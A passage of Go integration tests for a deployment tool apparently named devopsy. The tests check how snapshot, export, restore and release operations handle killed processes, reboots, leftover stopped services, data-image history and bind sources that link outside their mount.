	snap := filepath.Join(base, "snapshots", m[1])
	write(t, filepath.Join(snap, images.ListFile), "mariadb:11.8\tsha256:snap\tdb\tpulled\tmariadb@sha256:snap\t\t\t11.8\t11.8\n", 0o644)
	write(t, filepath.Join(snap, remote.SnapshotData, "images"), "data\tdb\nran\t1\tdb\tran\tmariadb:11.8\tsha256:snap\tmariadb@sha256:snap\t11.8\t11.8\n", 0o600)
	// Since: the restart held db on release 2's 12.1 image.
	current := filepath.Join(base, "current")
	write(t, releaseFile(t, current, images.ListFile), "shop-prod-app\t\tapp\town\nmariadb:11.8\tsha256:twelve\tdb\tpulled\tmariadb@sha256:twelve\t\t\t12.1\t11.8\tmariadb:11.8\tsha256:snap\n", 0o644)
	write(t, releaseFile(t, current, images.ComposeFile), "services:\n  \"db\":\n    image: \"mariadb@sha256:twelve\"\n    labels:\n      \"devopsy.digest\": \"mariadb@sha256:twelve\"\n      \"devopsy.held\": \"2\"\n", 0o644)
	history := filepath.Join(base, images.HistoryFile)
	write(t, history, "1\tdb\tran\tmariadb:11.8\tsha256:snap\tmariadb@sha256:snap\t11.8\t11.8\n2\tdb\tran\tmariadb:11.8\tsha256:twelve\tmariadb@sha256:twelve\t12.1\t11.8\n", 0o644)
	env := []string{"FAKE_DB_IMAGE=mariadb:11.8", "FAKE_DB_VERSION=11.8", "FAKE_IMAGES=sha256:twelve=mariadb@sha256:twelve sha256:snap=mariadb@sha256:snap", "FAKE_NAMES=mariadb:11.8=sha256:snap"}
	out, code = s.run(env, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
	if code != 0 || !strings.Contains(out, "db runs ") || !strings.Contains(out, "own image again") {
		t.Fatalf("the --no-code restore (%d):\n%s", code, out)
	}
	if c := readString(releaseFile(t, current, images.ComposeFile)); heldIn(c, "mariadb:11.8") || !strings.Contains(c, "mariadb@sha256:snap") {
		t.Errorf("still held after the restore:\n%s", c)
	}
	if l := readString(releaseFile(t, current, images.ListFile)); !strings.Contains(l, "mariadb:11.8\tsha256:snap\tdb\tpulled\tmariadb@sha256:snap") {
		t.Errorf("the listing after the restore:\n%s", l)
	}
}

// A take stops every service with data and its dependents, then starts
// them again: on data where a bind source already leads out of its entry
// through a link (left by hand, or by a release before the mounts check
// refused it), the start gate refuses that start, so the take must
// refuse before it stops anything (principle: check everything before
// changing anything), never leave the environment's services down after
// a snapshot, a read-only operation.
func TestSnapshotTakeRefusesLeavingBindsBeforeStopping(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	// app, without data, depends on db: a take stops it with db.
	write(t, s.log+".shop-prod", "FAKE_APP=none\nFAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.releaseProd(nil)
	if err := os.Symlink("/", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	s.logs()
	out, code := s.run(nil, "@prod", "--snapshot")
	docker, _ := s.logs()
	stopped := strings.TrimSpace(readString(s.log + ".stopped.shop-prod"))
	if stopped != "" {
		t.Errorf("a take on data with a link out of its entry at a bind source (%d) left %q stopped:\n%s\n%s", code, stopped, out, docker)
	}
}

// An export on a target stops its set (db, own, and app, which depends
// on it) and starts it again on the same data: with a bind source
// leading out of its entry through a link there, the start gate refuses
// that start, so the export must refuse before it stops anything, never
// leave the services down after a read of the data.
func TestExportRefusesLeavingBindsBeforeStopping(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.releaseProd(nil)
	if err := os.Symlink("/", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	s.logs()
	_, errs, code := s.runIO(nil, nil, "@prod", "--export", "db")
	docker, _ := s.logs()
	stopped := strings.TrimSpace(readString(s.log + ".stopped.shop-prod"))
	if stopped != "" || strings.Contains(docker, " stop ") {
		t.Errorf("an export on data with a link out of its entry at a bind source (%d) left %q stopped:\n%s\n%s", code, stopped, errs, docker)
	}
}

// A release snapshot's stopped pass leaves what it stopped for the new
// release's run step to start under the new code: nothing starts on the
// release it replaces, so the start gate before its stop must judge the
// release that starts them. Here the release before mounted
// mnt/storage/public, now a link to /, and the new one mounts only
// mnt/storage (its --check-mounts passes): the release goes live, its
// snapshot taken, rather than being refused for a mount it drops.
func TestReleaseSnapshotGateJudgesTheNewRelease(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_APP=none\n", 0o644)
	s.envConfig("prod", "{snapshots: {release: true}, env: {FAKE_APP_MOUNT2: /storage/public}}")
	s.releaseProd(nil)
	if err := os.Symlink("/", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	conf := filepath.Join(s.dot, "config.yaml")
	write(t, conf, strings.Replace(readString(conf), ", env: {FAKE_APP_MOUNT2: /storage/public}", "", 1), 0o644)
	a := s.current("prod")
	out, code := s.run(nil, "@prod", "--release")
	docker, _ := s.logs()
	if code != 0 || s.current("prod") == a {
		t.Errorf("a release dropping the mount through the link, with release snapshots (%d), current %q (was %q):\n%s\n%s", code, s.current("prod"), a, out, docker)
	}
}

// A sync's push killed outright on the parent (SIGKILL, the OOM killer)
// leaves the parent's services it stopped down, the record's stop and
// own lines naming them; a release killed between its switch and its
// run step leaves its release snapshot's stop lines the same way (or a
// reboot there: the containers stopped stay stopped). Nothing holds the
// locks then, so a take, holding the release, sync and snapshot locks,
// finds them a leftover, as it does a cut take's snapshot lines: it
// starts them. Found by hand (2026-10-27): prod's site stayed down
// through a take until a child happened to sync, and --status said
// nothing.
func TestTakeStartsLeftoverStops(t *testing.T) {
	t.Parallel()
	for name, rec := range map[string]string{
		"a push killed outright":       "stop db push.1\nstop app push.1\nown 1793075295.e34744 db\nown 1793075295.e34744 app\n",
		"a release killed past switch": "stop db release.1\nstop app release.1\n",
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			s := newSyncSetup(t)
			s.releaseProd(nil)
			record := filepath.Join(s.root, "shop", "prod", ".devopsy-sync.services")
			write(t, record, rec, 0o644)
			write(t, s.log+".stopped.shop-prod", "db\napp\n", 0o644)
			if out, _ := s.run(nil, "@prod", "--status"); !strings.Contains(out, "an earlier operation left db and app stopped") {
				t.Errorf("--status over %s named nothing left stopped:\n%s", name, out)
			}
			out, code := s.run(nil, "@prod", "--snapshot")
			stopped := strings.Fields(readString(s.log + ".stopped.shop-prod"))
			if code != 0 || slices.Contains(stopped, "db") || slices.Contains(stopped, "app") || strings.Contains(readString(record), "stop ") {
				t.Errorf("a take over %s (%d) left %v stopped, record %q:\n%s", name, code, stopped, readString(record), out)
			}
		})
	}
}

// A reboot in the middle of an operation (a take's stopped pass, an
// export, a release past its switch) leaves what it stopped down:
// Docker brings back no container compose stopped, and nothing on the
// server settles at boot (no daemon, no boot hook). Until a lock-taker
// of the environment comes, --status names them, and every command that
// only reads leaves them as they are; each command its line names then
// starts them. This pins today's behavior, so a change to it (a settle
// at boot, a command of its own) is a decision, not an accident.
func TestLeftStopsAfterReboot(t *testing.T) {
	t.Parallel()
	setup := func(t *testing.T) (*syncSetup, string) {
		s := newSyncSetup(t)
		s.releaseProd(nil)
		if out, code := s.run(nil, "@dev", "--release"); code != 0 {
			t.Fatalf("dev's first release (%d):\n%s", code, out)
		}
		record := filepath.Join(s.root, "shop", "dev", ".devopsy-sync.services")
		write(t, record, "stop db release.1\nstop app release.1\n", 0o644)
		write(t, s.log+".stopped.shop-dev", "db\napp\n", 0o644)
		s.logs()
		return s, record
	}
	down := func(s *syncSetup) bool {
		stopped := strings.Fields(readString(s.log + ".stopped.shop-dev"))
		return slices.Contains(stopped, "db") && slices.Contains(stopped, "app")
	}

	t.Run("read only", func(t *testing.T) {
		t.Parallel()
		s, record := setup(t)
		for _, args := range [][]string{{"--status"}, {"--releases"}, {"--log"}, {"--snapshots"}, {"--status"}} {
			out, _ := s.run(nil, append([]string{"@dev"}, args...)...)
			if !down(s) || readString(record) != "stop db release.1\nstop app release.1\n" {
				t.Errorf("%v changed what was left stopped, record %q:\n%s", args, readString(record), out)
			}
		}
		if out, _ := s.run(nil, "@dev", "--status"); !strings.Contains(out, "an earlier operation left db and app stopped: the next release, sync, import or snapshot here starts those still down") {
			t.Errorf("--status after a reboot:\n%s", out)
		}
	})

	for name, run := range map[string]func(s *syncSetup) (string, int){
		"release": func(s *syncSetup) (string, int) { return s.run(nil, "@dev", "--release") },
		"sync":    func(s *syncSetup) (string, int) { return s.run(nil, "@dev", "--sync", "--yes") },
		"import": func(s *syncSetup) (string, int) {
			_, errs, code := s.runIO(nil, tarOf(s.t, map[string]string{"db/ibdata": "rows\n"}), "@dev", "--import", "db", "--yes")
			return errs, code
		},
		"snapshot": func(s *syncSetup) (string, int) { return s.run(nil, "@dev", "--snapshot") },
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			s, record := setup(t)
			out, code := run(s)
			if code != 0 || down(s) || strings.Contains(readString(record), "stop ") {
				t.Errorf("%s after a reboot (%d) left stopped %v, record %q:\n%s", name, code, strings.Fields(readString(s.log+".stopped.shop-dev")), readString(record), out)
			}
		})
	}
}

// An --export killed outright on the server (SIGKILL, the OOM killer)
// while its tar runs leaves what it stopped down, as a push killed there
// does: its stops must be recorded, so --status names them and the next
// lock-taker starts them. Found by hand (2026-10-27): prod's database
// and app stayed down, with no record, through a take, --status silent,
// and the operator saw only ssh's 255; only a release brought them back.
func TestExportKilledLeavesItsStops(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	_, errs, _ := s.runIO([]string{"FAKE_KILL_EXPORT=1"}, nil, "@prod", "--export", "db")
	stopped := strings.Fields(readString(s.log + ".stopped.shop-prod"))
	if !slices.Contains(stopped, "db") {
		t.Fatalf("the killed export left nothing stopped (%v), the fake did not kill it:\n%s", stopped, errs)
	}
	if out, _ := s.run(nil, "@prod", "--status"); !strings.Contains(out, "an earlier operation left db") {
		t.Errorf("--status after an export killed outright named nothing left stopped (%v):\n%s", stopped, out)
	}
	out, code := s.run(nil, "@prod", "--snapshot")
	if stopped := strings.Fields(readString(s.log + ".stopped.shop-prod")); code != 0 || slices.Contains(stopped, "db") || slices.Contains(stopped, "app") {
		t.Errorf("a take after an export killed outright (%d) left %v stopped:\n%s", code, stopped, out)
	}
}

// A release killed between its switch and its run step (its activation's
// shell killed outright, or a reboot there) leaves its release snapshot's
// stopped set as stop lines, their containers the previous release's, on
// the previous release's images. The next lock-taker's settle starts them
// (settleStops): a plain compose start runs those containers, the old
// code's image under the new current, which --status, comparing a
// container with its own label, never names. It must make them again on
// what the current release gives them, as startLeftDown and
// restoreServices do (images.Recreate). Found by hand (2026-10-27, a
// reboot mid-release): prod ran the release before's app while
// --releases and --status named the new one current.
func TestSettleStopsStartsCurrentImages(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	base := filepath.Join(s.root, "shop", "prod")
	// The new release, current: app given x@sha256:new. Its container is
	// the release before's, on x@sha256:old, stopped by the release
	// snapshot and never made again: the run step did not run.
	write(t, filepath.Join(base, s.current("prod"), "devopsy-compose.yaml"),
		"services:\n  \"app\":\n    labels:\n      \"devopsy.digest\": \"x@sha256:new\"\n", 0o644)
	write(t, s.log+".containers.shop-prod", "app x@sha256:old\n", 0o644)
	write(t, filepath.Join(base, ".devopsy-sync.services"), "stop db release.1\nstop app release.1\n", 0o644)
	write(t, s.log+".stopped.shop-prod", "db\napp\n", 0o644)
	s.logs()
	out, code := s.run(nil, "@prod", "--snapshot")
	docker, _ := s.logs()
	starts := ""
	for _, line := range strings.Split(docker, "\n") {
		if strings.Contains(line, " start ") || strings.Contains(line, " up ") {
			starts += line + "\n"
		}
	}
	if c := readString(s.log + ".containers.shop-prod"); code != 0 || !strings.Contains(c, "app x@sha256:new") {
		t.Errorf("the settle (take %d) started app's container from the release before, on x@sha256:old, never made again on the current release's x@sha256:new (containers %q):\n%s\n%s", code, c, out, starts)
	}
}

// The settle that makes a data service again on what the current release
// holds it on (startStops, a release killed between its switch and its
// run step) runs that image on the data, so the data's history must say
// so, as img ran after a run step does. Found by hand (OrbStack,
// 2026-10-27): a --release --accept-image database (mariadb:11.8 to
// 12.1) whose activation shell was killed right after its switch; the
// next take's settle made the database again on 12.1, which upgraded its
// data, while the history still ended on 11.8 and the release's
// devopsy-forced stayed; a --rollback then held the database on 11.8,
// the history's last, and ran it on the data 12.1 had upgraded: data
// went back. With versions: the history must end on the version that
// ran, or a rollback below it would pass.
// The same when the activation's shell is killed during its run step,
// after its up made the database on 12.1: img ran never came, the
// settle after starts nothing, and the next release without
// --accept-image was refused, the database said never to have run the
// image it was running.
func TestSettleStopsRecordsWhatRanOnTheData(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name string
		// container is db's container: the release before's, stopped by
		// the release snapshot, its run step never run; or already the
		// run step's, on the new image, its shell killed before img ran
		// and release-record done.
		container, stopped string
		// record is the record's lines (none without release
		// snapshots); then runs the next lock-taker: a take, else a
		// rollback's activation, which records before anything reads the
		// history (a failed --rollback: no release before it).
		record string
		next   []string
	}{
		{"the run step never ran", "db y@sha256:old sha256:old\n", "db\n", "stop db release.1\n", []string{"--snapshot"}},
		{"the run step killed after its up", "db y@sha256:new sha256:new\n", "", "stop db release.1\n", []string{"--snapshot"}},
		{"no release snapshots, the next activation", "db y@sha256:new sha256:new\n", "", "", []string{"--rollback"}},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			s := newSyncSetup(t)
			s.releaseProd(nil)
			base := filepath.Join(s.root, "shop", "prod")
			rel := filepath.Join(base, s.current("prod"))
			// The new release, current: db held on y@sha256:new, a data
			// service in its listing; the history's last is y@sha256:old.
			write(t, filepath.Join(rel, "devopsy-compose.yaml"),
				"services:\n  \"db\":\n    image: \"y@sha256:new\"\n    labels:\n      \"devopsy.digest\": \"y@sha256:new\"\n", 0o644)
			write(t, filepath.Join(rel, "devopsy-images"), "y:12\tsha256:new\tdb\tpulled\ty@sha256:new\t\t\t12\t12\n", 0o644)
			write(t, filepath.Join(base, ".devopsy-data-images"), "1793000000\tdb\tran\ty:11\tsha256:old\ty@sha256:old\t11\t11\n", 0o644)
			write(t, s.log+".containers.shop-prod", c.container, 0o644)
			if c.record != "" {
				write(t, filepath.Join(base, ".devopsy-sync.services"), c.record, 0o644)
			}
			write(t, s.log+".stopped.shop-prod", c.stopped, 0o644)
			out, code := s.run([]string{"FAKE_IMAGES=sha256:new=y@sha256:new sha256:old=y@sha256:old"}, append([]string{"@prod"}, c.next...)...)
			if cs := readString(s.log + ".containers.shop-prod"); (code != 0) != (c.next[0] == "--rollback") || !strings.Contains(cs, "db y@sha256:new") {
				t.Fatalf("setup: after the settle (take %d) db does not run y@sha256:new (containers %q):\n%s", code, cs, out)
			}
			h := readString(filepath.Join(base, ".devopsy-data-images"))
			lines := strings.Split(strings.TrimSpace(h), "\n")
			if last := lines[len(lines)-1]; !strings.Contains(last, "sha256:new") || !strings.HasSuffix(last, "\t12\t12") {
				t.Errorf("db runs y@sha256:new (version 12) on its data, but after the settle its history still ends on %q: a rollback to version 11 would pass\n%s", last, out)
			}
		})
	}
}

// A take's stopped pass killed outright on the server (SIGKILL, the OOM
// killer) starts what it stopped at once, under the locks the take still
// holds, and says so: found by hand (2026-10-27), the site stayed down
// until the next lock-taker, with only the shell's "Killed".
func TestTakeKilledStartsItsSet(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run([]string{"FAKE_KILL_SNAPSHOT_TAR=1"}, "@prod", "--snapshot")
	stopped := strings.Fields(readString(s.log + ".stopped.shop-prod"))
	record := readString(filepath.Join(s.root, "shop", "prod", ".devopsy-sync.services"))
	if code == 0 || !strings.Contains(out, "its devopsy on the server was killed") || slices.Contains(stopped, "db") || slices.Contains(stopped, "app") || strings.Contains(record, "snapshot ") {
		t.Errorf("a take killed in its stopped pass (%d) left %v stopped, record %q:\n%s", code, stopped, record, out)
	}
}

// A restore's data step or an import killed outright on the server
// (SIGKILL, the OOM killer) after its first write leaves the
// environment marked, its services down: the operator is told so, with
// the way out, as after one that failed. Found by hand (2026-10-27): an
// --import and a --no-code restore printed only the shell's "Killed",
// a full restore "release ... not made current", as if nothing changed.
func TestKilledDataStepSaysMark(t *testing.T) {
	t.Parallel()
	for _, args := range [][]string{{"--import"}, {"--no-code"}, {}} {
		name := strings.Join(args, " ")
		if name == "" {
			name = "full restore"
		}
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			s := newSyncSetup(t)
			s.releaseProd(nil)
			base := filepath.Join(s.root, "shop", "prod")
			var errs string
			if len(args) > 0 && args[0] == "--import" {
				_, errs, _ = s.runIO([]string{"FAKE_KILL_IMPORT=1"}, tarOf(t, map[string]string{"storage/f": "x\n"}), "@prod", "--import", "app", "--yes")
				// Its spool, a whole dump, goes with it.
				if spools, _ := filepath.Glob(filepath.Join(base, remote.StreamSpoolPrefix+"*")); len(spools) > 0 {
					t.Errorf("the killed import left its spool: %v", spools)
				}
				// Nothing runs on its data, as it says: the script ends it, since
				// only the next import of the service would.
				if down := strings.Fields(readString(s.log + ".stopped.shop-prod")); !slices.Contains(down, "app") {
					t.Errorf("the killed import said nothing runs on its data, and %v alone is down:\n%s", down, errs)
				}
				if rec := readString(filepath.Join(base, syncState)); !strings.Contains(rec, "stop app ") {
					t.Errorf("app is not in the record %q:\n%s", rec, errs)
				}
			} else {
				out, code := s.run(nil, "@prod", "--snapshot")
				m := snapshotID.FindStringSubmatch(out)
				if code != 0 || m == nil {
					t.Fatalf("take (%d):\n%s", code, out)
				}
				errs, _ = s.run([]string{"FAKE_KILL_IMPORT=1"}, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
			}
			if readMark(base) == nil {
				t.Fatalf("no mark: the kill came before the first write:\n%s", errs)
			}
			if !strings.Contains(errs, "did not complete") {
				t.Errorf("killed after its first write, the environment marked, the operator was not told:\n%s", errs)
			}
		})
	}
}

// A full restore's data step killed outright on the server (SIGKILL, the
// OOM killer) before its first write, here during its stop: nothing
// restored, no mark, and its script, still holding the locks, starts
// what the record names it stopped and says so, as a --no-code restore's
// and an import's do (TestImportBeforeFirstWrite, killedSays). Otherwise
// the set stays down, unmarked, until the next release, sync, import or
// snapshot of the environment, the operator told only that the release
// was not made current.
func TestKilledRestoreBeforeFirstWriteStartsSet(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	s.logs()
	stopping := filepath.Join(t.TempDir(), "stopping")
	outFile, err := os.CreateTemp(t.TempDir(), "out")
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(binary, "@prod", "--snapshots", "restore", m[1], "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "FAKE_STOPPED_WAIT="+stopping)
	cmd.Stdin = strings.NewReader("")
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	waitFile(t, stopping, "the restore's stop", startWait, func() string { return readString(outFile.Name()) })
	pid, err := strconv.Atoi(strings.TrimSpace(readString(stopping)))
	if err != nil {
		t.Fatal(err)
	}
	_ = syscall.Kill(pid, syscall.SIGKILL)
	write(t, stopping+".go", "", 0o644)
	_ = cmd.Wait()
	out = readString(outFile.Name())
	base := filepath.Join(s.root, "shop", "prod")
	down := strings.TrimSpace(readString(s.log + ".stopped.shop-prod"))
	if cmd.ProcessState.ExitCode() == 0 || readMark(base) != nil {
		t.Fatalf("restored (%d), or marked %+v, though killed before its first write:\n%s", cmd.ProcessState.ExitCode(), readMark(base), out)
	}
	if down != "" || fileExists(filepath.Join(base, ".devopsy-sync.services")) || !strings.Contains(out, "before its first write") {
		t.Errorf("killed before its first write: %q left down, record %q, said:\n%s", down, readString(filepath.Join(base, ".devopsy-sync.services")), out)
	}
}

// A --no-code restore runs the current release's run step again
// (--release-steps release run, as a sync's holder does), so on a release,
// a full restore or a restart cut off past its switch (ActivatingFile) it
// removes the mark once that run step went through, as the sync's run step
// does (clearCut): the release has had its run step, and neither --status
// nor the next --reload (cutRefusal) may still take it for cut. A cut
// rollback's mark stays.
func TestNoCodeRestoreCut(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	s.logs()
	base := filepath.Join(s.root, "shop", "prod")
	id := strings.TrimPrefix(s.current("prod"), "releases/")
	cut := filepath.Join(base, remote.ActivatingFile)
	for kind, line := range map[string]string{
		"release": id + "\trelease\t\t\n",
		"restore": id + "\trestore\t" + id + "\t" + m[1] + "\n",
		// A restart's mark names the release restarted, current, and
		// the failed one next.
		"restart": id + "\trestart\t20991231235959\t\n",
	} {
		write(t, cut, line, 0o644)
		out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
		if code != 0 || !strings.Contains(out, "deploy in shop-prod") {
			t.Fatalf("the --no-code restore over a cut %s (%d):\n%s", kind, code, out)
		}
		if _, err := os.Stat(cut); err == nil {
			t.Errorf("the cut %s's run step ran (the restore's), and it still counts as cut:\n%s", kind, out)
		}
	}
	reload, rcode := s.run(nil, "@prod", "--reload")
	if rcode != 0 || strings.Contains(reload, "cut off past its switch") {
		t.Errorf("the reload after the restore's run step is refused (%d):\n%s", rcode, reload)
	}
	// A cut rollback stays: only a --rollback finishes it, which marks the release it left.
	write(t, cut, id+"\trollback\t20991231235959\t\n", 0o644)
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
	if _, err := os.Stat(cut); code != 0 || err != nil {
		t.Errorf("the --no-code restore over a cut rollback (%d) took its mark (%v), which only a --rollback finishes:\n%s", code, err, out)
	}
}

// A restore's question offers a snapshot first as a hint, its command
// after "$ ", at a terminal and, without one, under the failure.
func TestRestoreQuestionOffersSnapshotAsAHint(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1])
	if code == 0 || !strings.Contains(out, "nothing restored: no terminal to confirm it on") {
		t.Fatalf("restore without a terminal (%d):\n%s", code, out)
	}
	if strings.Contains(out, "--snapshot first keeps it") || !strings.Contains(out, "devopsy: | $ devopsy @prod --snapshot\n") {
		t.Errorf("the question names --snapshot in its words, not as a hint:\n%s", out)
	}
}

// What decides whether a restore will work is said before its question, at a terminal, while
// --with-env can still be added: the snapshot's shared/.env differing (a snapshot from another
// server, whose data takes another password), and the data not fitting. The look is announced,
// and its hint is the same restore with --with-env. Without a terminal no tar is read:
// the question refuses, after the .env difference alone, which --with-env may still change.
// With --yes it is said before anything stops, and once; and once when
// the look could not complete (the snapshot lock held: it never waits), by the restore.
//
// A snapshot taken of another target (prod's, imported into solo) says so in the same places,
// both by their resolved addresses, as info: before the refusal without a terminal, --with-env
// or not, before the question at one, and with --yes before anything stops, once each. A
// target's own snapshot says nothing of where it comes from.
func TestRestoreSaysItsRisksBeforeItsQuestion(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	// solo's restores take a snapshot of the data they replace first, which stops its
	// services: what a restore says before anything stops comes before that stop too.
	s.snapshotted("solo", "true", false)
	s.releaseProd(nil)
	base := filepath.Join(s.root, "shop", "prod")
	write(t, filepath.Join(base, "shared", ".env"), "DB_PASSWORD=old\n", 0o600)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	write(t, filepath.Join(base, "shared", ".env"), "DB_PASSWORD=new\n", 0o600)
	// Said by the server's devopsy: at a terminal under its second mark.
	const differs = "devopsy: warning: the snapshot's shared/.env differs from the environment's in DB_PASSWORD: kept as it is\n"
	const differsShown = "devopsy@one: warning: the snapshot's shared/.env differs from the environment's in DB_PASSWORD: kept as it is\n"
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1])
	if i := strings.Index(out, differs); code == 0 || i < 0 || i > strings.Index(out, "nothing restored: no terminal to confirm it on") || strings.Contains(out, "looking at") || !strings.Contains(out, "$ devopsy @prod --snapshots restore "+m[1]+" --with-env\n") {
		t.Errorf("without a terminal, the difference not said before the refusal, or the tars read (%d):\n%s", code, out)
	}
	out, code = atTerminalRun(t, s, "nope\n", "@prod", "--snapshots", "restore", m[1])
	if i := strings.Index(out, differsShown); code == 0 || i < 0 || i < strings.Index(out, "devopsy: looking at snapshot "+m[1]+" before asking\n") || i > strings.Index(out, "to go on, type") || !strings.Contains(out, "$ devopsy @prod --snapshots restore "+m[1]+" --with-env\n") {
		t.Errorf("the question, without the difference announced before it (%d):\n%s", code, out)
	}
	// Answered, a restore and a --no-code one say it once, in the look before the question
	// (RestoreLookedEnv), never again past it; the look reads the tars (no fake's mkdir).
	for _, words := range [][]string{nil, {"--no-code"}} {
		out, code = atTerminalRun(t, s, "shop/prod\n", append([]string{"@prod", "--snapshots", "restore", m[1]}, words...)...)
		if i := strings.Index(out, differsShown); code != 0 || i < 0 || i > strings.Index(out, "to go on, type") || strings.Count(out, differsShown) != 1 || strings.Contains(out, "mkdir:") {
			t.Errorf("%v: a look at a terminal, the difference not said once before the question (%d):\n%s", words, code, out)
		}
	}
	// Asked with --with-env, nothing differs that stays.
	if out, _ := atTerminalRun(t, s, "nope\n", "@prod", "--snapshots", "restore", m[1], "--with-env"); strings.Contains(out, "differs") {
		t.Errorf("the question with --with-env names a difference:\n%s", out)
	}
	// The snapshot lock held when the look tries it: the restore, past the question, looks.
	held := *s
	bin := filepath.Join(t.TempDir(), "bin")
	write(t, filepath.Join(bin, "flock"), "#!/bin/sh\n[ \"$*\" != '-n 6' ] || exit 1\nexec "+filepath.Join(filepath.Dir(s.root), "bin", "flock")+" \"$@\"\n", 0o755)
	held.env = append(slices.Clone(s.env), "PATH="+bin+":"+filepath.Join(filepath.Dir(s.root), "bin")+":/usr/bin:/bin")
	out, code = atTerminalRun(t, &held, "shop/prod\n", "@prod", "--snapshots", "restore", m[1])
	if i := strings.Index(out, differsShown); code != 0 || i < strings.Index(out, "to go on, type") || i > strings.Index(out, "restoring mnt/") || strings.Count(out, differsShown) != 1 {
		t.Errorf("a look that could not complete, the difference not said once by the restore (%d):\n%s", code, out)
	}
	// The look said the difference and could not read the tars then (its container fails):
	// the restore, which reads them itself, says the difference no more (RestoreSaidEnv).
	cut := *s
	bin = filepath.Join(t.TempDir(), "bin")
	write(t, filepath.Join(bin, "docker"), "#!/bin/sh\ncase \"$*\" in *-look*) exit 1 ;; esac\nexec "+filepath.Join(filepath.Dir(s.root), "bin", "docker")+" \"$@\"\n", 0o755)
	cut.env = append(slices.Clone(s.env), "PATH="+bin+":"+filepath.Join(filepath.Dir(s.root), "bin")+":/usr/bin:/bin")
	out, code = atTerminalRun(t, &cut, "shop/prod\n", "@prod", "--snapshots", "restore", m[1])
	if i := strings.Index(out, differsShown); code != 0 || i < 0 || i > strings.Index(out, "to go on, type") || strings.Count(out, differsShown) != 1 {
		t.Errorf("a look that said the difference and could not read the tars, the difference not said once, before the question (%d):\n%s", code, out)
	}
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	if i := strings.Index(out, differs); code != 0 || i < 0 || i > strings.Index(out, "restoring mnt/") || strings.Count(out, differs) != 1 {
		t.Errorf("--yes, the difference not said once before the data goes (%d):\n%s", code, out)
	}
	if strings.Contains(out, sourceSaid) {
		t.Errorf("a target's own snapshot, said to come from elsewhere:\n%s", out)
	}

	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", m[1])
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	if out, code := s.run(nil, "@solo", "--release"); code != 0 {
		t.Fatalf("solo release (%d):\n%s", code, out)
	}
	write(t, filepath.Join(s.root, "shop", "solo", "shared", ".env"), "DB_PASSWORD=solo\n", 0o600)
	_, errs, code = s.runIO(nil, exported, "@solo", "--snapshots", "import")
	im := regexp.MustCompile(`imported snapshot ` + m[1] + ` as ([0-9]{14})`).FindStringSubmatch(errs)
	if code != 0 || im == nil {
		t.Fatalf("import into solo (%d):\n%s", code, errs)
	}
	source := "snapshot " + im[1] + sourceSaid + "@devopsy@one:prod, not of @devopsy@one:solo\n"
	for _, words := range [][]string{nil, {"--with-env"}} {
		out, code = s.run(nil, append([]string{"@solo", "--snapshots", "restore", im[1]}, words...)...)
		if i := strings.Index(out, "devopsy: "+source); code == 0 || i < 0 || i > strings.Index(out, "nothing restored: no terminal to confirm it on") || strings.Count(out, source) != 1 {
			t.Errorf("%v: without a terminal, the snapshot's source not said once before the refusal (%d):\n%s", words, code, out)
		}
	}
	out, code = atTerminalRun(t, s, "shop/solo\n", "@solo", "--snapshots", "restore", im[1], "--no-code")
	if i := strings.Index(out, "devopsy@one: "+source); code != 0 || i < strings.Index(out, "devopsy: looking at snapshot "+im[1]+" before asking\n") || i > strings.Index(out, "to go on, type") || strings.Count(out, source) != 1 {
		t.Errorf("at a terminal, the snapshot's source not said once before the question (%d):\n%s", code, out)
	}
	// With --yes both come before anything stops, the stop of the restore's own snapshot of
	// the data it replaces included.
